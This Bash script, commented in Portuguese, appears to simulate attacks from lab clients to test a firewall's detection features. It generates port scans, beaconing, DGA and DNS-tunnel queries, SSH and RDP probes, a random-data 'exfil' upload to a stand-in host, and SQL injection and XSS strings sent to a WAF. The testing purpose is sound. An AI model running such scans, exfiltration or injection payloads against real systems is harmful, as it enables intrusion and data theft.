#!/bin/bash
# Simula ataques a partir dos dois clientes do laboratório. Rode como root no Linux.
# Os alvos são servidores falsos em 10.60.0.11 a .16, do outro lado do firewall: rode `alvos` antes.
# uso: ataques.sh alvos|limpo|varredura|beacon|dga|tunel|isca|lateral|forca|dlp|eicar|app|exfil|waf
A="ip netns exec c101"; B="ip netns exec c102"
FW=192.168.1.1
case "$1" in
alvos) for i in 11 12 13 14 15 16; do ip addr add 10.60.0.$i/32 dev lo 2>/dev/null; done; ip addr add 203.0.113.9/32 dev lo 2>/dev/null; exec python3 "$(dirname "$0")/alvos.py" ;;
limpo) for u in https://www.gov.br https://www.wikipedia.org https://www.debian.org; do $A curl -s -m 15 -o /dev/null -w "$u %{http_code}\n" "$u"; done ;;
varredura) $B python3 - <<'P'
import socket
for p in range(1, 700):
    s = socket.socket(); s.settimeout(0.02)
    try: s.connect(('10.60.0.11', p))
    except OSError: pass
    s.close()
P
;;
beacon) $A python3 - <<'P'
import socket, time
for i in range(14):  # um contato a cada 25 s por 5 min e meio, como um programa que espera ordens
    try:
        s = socket.create_connection(('203.0.113.9', 80), 3); s.sendall(b'GET /x HTTP/1.0\r\nHost: painel.example\r\n\r\n'); s.recv(200); s.close()
    except OSError: pass
    time.sleep(25)
P
;;
dga) $B python3 - <<'P'
import random, socket
for i in range(30):
    n = ''.join(random.choice('bcdfghjklmnpqrstvwxz0123456789') for _ in range(16))
    q = b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + bytes([16]) + n.encode() + b'\x03com\x00\x00\x01\x00\x01'
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1); s.sendto(q, ('8.8.8.8', 53))
    try: s.recv(512)
    except OSError: pass
P
;;
tunel) $B python3 - <<'P'
import os, socket, time
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
for i in range(130):
    n = os.urandom(20).hex()
    s.sendto(b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + bytes([40]) + n.encode() + b'\x05tunel\x07example\x03net\x00\x00\x10\x00\x01', ('8.8.8.8', 53)); time.sleep(.1)
P
;;
isca) $B bash -c "timeout 2 bash -c 'exec 3<>/dev/tcp/$FW/3389; head -c 10 <&3' ; true" ;;
forca) for i in $(seq 40); do $B timeout 1 bash -c "exec 3<>/dev/tcp/10.60.0.11/22; head -c 20 <&3" >/dev/null 2>&1; done ;;
lateral) for i in 11 12 13 14 15 16; do $B timeout 1 bash -c "exec 3<>/dev/tcp/10.60.0.$i/3389; head -c 5 <&3" ; done ;;
dlp) $A curl -s -m 10 -o /dev/null -w '%{http_code}\n' -d 'nome=Teste&cpf=529.982.247-25' http://httpbin.org/post ;;
eicar) $A curl -s -m 20 -o /tmp/eicar.zip -w 'http %{http_code}, %{size_download} bytes\n' http://10.60.0.12:8000/eicar.zip ;;
app) for u in https://www.tiktok.com https://www.gov.br; do $A curl -s -m 8 -o /dev/null -w "$u %{http_code}\n" "$u" || echo "$u bloqueado"; done ;;
exfil) $A bash -c 'head -c 70000000 /dev/urandom | curl -s -m 40 -o /dev/null -w "%{http_code} %{size_upload}\n" --data-binary @- http://203.0.113.9/envio' ;;
waf) for u in '/?produto=12' '/?id=1%27%20union%20select%20user,password%20from%20users--%20' '/?q=%3Cscript%3Ealert(1)%3C/script%3E'; do
    # o nginx responde a página de bloqueio com código 200: olhe o texto, não o código
    $A curl -s -m 5 -A 'Mozilla/5.0 Firefox/145' -H 'Host: loja.teste' "http://$FW:8081$u" | grep -q 'Request Denied' && echo "$u bloqueado" || echo "$u passou"; done ;;
*) sed -n 4p "$0" ;;
esac
